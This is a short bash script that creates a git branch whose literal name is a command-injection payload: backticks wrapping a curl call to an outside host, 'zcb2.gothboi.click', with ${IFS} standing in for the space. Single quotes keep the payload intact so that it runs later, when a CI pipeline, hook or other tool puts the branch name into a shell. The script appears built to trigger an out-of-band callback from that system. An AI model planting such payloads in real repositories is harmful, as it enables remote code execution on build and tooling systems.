#!/bin/bash

# Create the branch with the literal name including backticks
# Using single quotes to prevent shell interpretation
git checkout -b '`curl${IFS}zcb2.gothboi.click`'

# Check if branch creation was successful
if [ $? -eq 0 ]; then
    echo "Branch created successfully"
    git branch
else
    echo "Branch creation failed"
    exit 1
fi